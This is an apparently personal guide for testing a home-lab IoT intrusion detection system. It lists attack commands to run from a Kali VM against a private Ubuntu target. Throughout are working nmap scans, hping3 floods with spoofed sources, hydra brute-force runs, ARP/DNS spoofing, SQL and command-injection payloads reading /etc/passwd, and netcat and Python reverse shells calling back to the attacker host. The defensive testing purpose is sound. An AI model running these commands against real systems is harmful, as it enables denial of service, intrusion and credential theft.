# 🚨 Complete IoT IDS Attack Testing Guide
## Test All Attack Categories from Your Kali VM

**Target IP**: `192.168.100.227` (Your Ubuntu IDS)  
**Source IP**: `192.168.100.244` (Your Kali VM)  
**Dashboard**: http://localhost:8001

---

## 🔍 **1. RECONNAISSANCE ATTACKS**

### Port Scanning
```bash
# Basic TCP SYN scan
nmap -sS -p 1-1000 192.168.100.227

# Stealth scan (slower, harder to detect)
nmap -sS -T2 -p 22,80,443,8080 192.168.100.227

# Aggressive scan with OS detection
nmap -A -p 1-100 192.168.100.227

# UDP port scan
sudo nmap -sU -p 53,161,123,69 192.168.100.227

# Service version detection
nmap -sV -p 22,80,443 192.168.100.227

# Full port range scan (will trigger multiple alerts)
nmap -p- 192.168.100.227
```

### Network Discovery
```bash
# Ping sweep
nmap -sn 192.168.100.0/24

# ARP scan
sudo nmap -PR 192.168.100.0/24

# ICMP ping
ping -c 10 192.168.100.227
```

---

## 💥 **2. FLOOD ATTACKS**

### SYN Flood Attacks
```bash
# Basic SYN flood
sudo hping3 -S -p 80 --flood 192.168.100.227

# Multi-port SYN flood
sudo hping3 -S -p ++1 --flood 192.168.100.227

# Randomized source SYN flood
sudo hping3 -S -p 80 --rand-source --flood 192.168.100.227

# Specific rate SYN flood (1000 packets/sec)
sudo hping3 -S -p 80 -i u1000 192.168.100.227
```

### UDP Flood Attacks
```bash
# UDP flood on DNS port
sudo hping3 -2 -p 53 --flood 192.168.100.227

# UDP flood with random data
sudo hping3 -2 -p 161 --rand-source --flood 192.168.100.227

# Multi-port UDP flood
for port in 53 123 161 69; do
    sudo hping3 -2 -p $port --flood 192.168.100.227 &
done
```

### ICMP Flood Attacks
```bash
# ICMP flood (ping flood)
sudo hping3 -1 --flood 192.168.100.227

# Large ICMP packets
sudo hping3 -1 -d 65000 --flood 192.168.100.227

# ICMP with random source
sudo hping3 -1 --rand-source --flood 192.168.100.227
```

### Connection Flood
```bash
# TCP connection flood
for i in {1..100}; do
    nc -w 1 192.168.100.227 80 &
done

# HTTP connection flood
for i in {1..50}; do
    curl -m 1 http://192.168.100.227 &
done
```

---

## 🤖 **3. BOTNET/MIRAI ATTACKS**

### Mirai-style Attacks
```bash
# Telnet brute force (Mirai behavior)
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.100.227 telnet

# SSH brute force
hydra -l root -P /usr/share/wordlists/rockyou.txt 192.168.100.227 ssh

# Multiple service brute force
hydra -l admin -p admin 192.168.100.227 http-get

# Simulate IoT device scanning
nmap -p 23,2323,80,8080 --script telnet-brute 192.168.100.227
```

---

## 🎭 **4. SPOOFING/MITM ATTACKS**

### ARP Spoofing
```bash
# ARP spoofing attack
sudo ettercap -T -M arp:remote /192.168.100.227// /192.168.100.1//

# Manual ARP spoofing
sudo arpspoof -i eth0 -t 192.168.100.227 192.168.100.1
```

### DNS Spoofing
```bash
# DNS spoofing with ettercap
sudo ettercap -T -M arp:remote -P dns_spoof /192.168.100.227//

# Fake DNS responses
sudo hping3 -2 -p 53 -s 53 192.168.100.227
```

### IP Spoofing
```bash
# Spoofed IP packets
sudo hping3 -a 8.8.8.8 -S -p 80 192.168.100.227

# Random source IP spoofing
sudo hping3 --rand-source -S -p 443 192.168.100.227
```

---

## 💉 **5. INJECTION ATTACKS**

### SQL Injection Simulation
```bash
# HTTP requests with SQL injection payloads
curl "http://192.168.100.227/login?user=admin'OR'1'='1&pass=admin"

# Multiple injection attempts
for payload in "' OR 1=1--" "'; DROP TABLE users--" "' UNION SELECT * FROM users--"; do
    curl "http://192.168.100.227/search?q=$payload"
done
```

### Command Injection
```bash
# Command injection in HTTP requests
curl "http://192.168.100.227/ping?host=127.0.0.1;cat /etc/passwd"

# Web shell attempts
curl -X POST -d "cmd=whoami" http://192.168.100.227/shell.php
```

---

## 🚪 **6. BACKDOORS & EXPLOITS**

### Reverse Shell Attempts
```bash
# Netcat reverse shell
nc -lvp 4444 &
curl "http://192.168.100.227/exploit?cmd=nc -e /bin/bash 192.168.100.244 4444"

# Python reverse shell
python3 -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('192.168.100.244',4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(['/bin/sh','-i']);"
```

### Exploit Attempts
```bash
# Buffer overflow simulation
python3 -c "print('A' * 1000)" | nc 192.168.100.227 80

# Web application exploits
curl -X POST -d "$(python3 -c 'print("A"*1000)')" http://192.168.100.227/login
```

---

## 🔄 **7. COMBINED ATTACK SCENARIOS**

### Multi-Vector Attack
```bash
# Launch multiple attacks simultaneously
sudo hping3 -S -p 80 --flood 192.168.100.227 &
nmap -sS -p 1-1000 192.168.100.227 &
sudo hping3 -2 -p 53 --flood 192.168.100.227 &
```

### Persistent Attack Campaign
```bash
# 5-minute attack campaign
timeout 300 sudo hping3 -S -p 80 --flood 192.168.100.227 &
timeout 300 nmap -sS -p 1-65535 192.168.100.227 &
timeout 300 sudo hping3 -1 --flood 192.168.100.227 &
```

---

## 📊 **TESTING METHODOLOGY**

### 1. **Single Attack Testing**
Run one attack type at a time and observe dashboard:
```bash
# Test 1: Port scan
nmap -sS -p 1-100 192.168.100.227

# Wait 30 seconds, then test 2: SYN flood
sudo hping3 -S -p 80 --flood 192.168.100.227
```

### 2. **Escalation Testing**
Start with low-intensity, then escalate:
```bash
# Low intensity
nmap -T2 -p 22,80,443 192.168.100.227

# Medium intensity  
nmap -T4 -p 1-1000 192.168.100.227

# High intensity
nmap -T5 -p- --min-rate 1000 192.168.100.227
```

### 3. **Stealth vs Aggressive**
```bash
# Stealth (may not trigger)
nmap -sS -T1 -p 80 192.168.100.227

# Aggressive (will definitely trigger)
nmap -A -T5 -p 1-1000 192.168.100.227
```

---

## 🎯 **EXPECTED DETECTION RESULTS**

| Attack Type | Expected Alert Level | Detection Time |
|-------------|---------------------|----------------|
| Port Scan (3+ ports) | MEDIUM | Immediate |
| SYN Flood (5+ SYNs) | CRITICAL | Immediate |
| Connection Flood (10+ conns) | HIGH | Immediate |
| Service Detection | MEDIUM | Immediate |
| UDP Flood | HIGH | Immediate |
| ICMP Flood | MEDIUM | Immediate |
| Brute Force | HIGH | 30 seconds |
| Injection Attempts | HIGH | Immediate |

---

## 🚨 **SAFETY NOTES**

⚠️ **IMPORTANT**: Only run these attacks against your own systems!
- Target: `192.168.100.227` (Your Ubuntu machine)
- Source: `192.168.100.244` (Your Kali VM)
- Monitor dashboard: http://localhost:8001

🛡️ **Stop attacks with**: `Ctrl+C` or `sudo pkill hping3`

---

## 🔥 **QUICK TEST SEQUENCE**

Run this sequence to test all major categories:

```bash
# 1. Reconnaissance
nmap -sS -p 1-100 192.168.100.227

# 2. SYN Flood (run for 10 seconds)
timeout 10 sudo hping3 -S -p 80 --flood 192.168.100.227

# 3. UDP Flood (run for 10 seconds)  
timeout 10 sudo hping3 -2 -p 53 --flood 192.168.100.227

# 4. Service Detection
nmap -sV -p 80,443 192.168.100.227

# 5. Connection Flood
for i in {1..20}; do nc -w 1 192.168.100.227 80 & done
```

**Watch your dashboard light up with detections! 🚀**
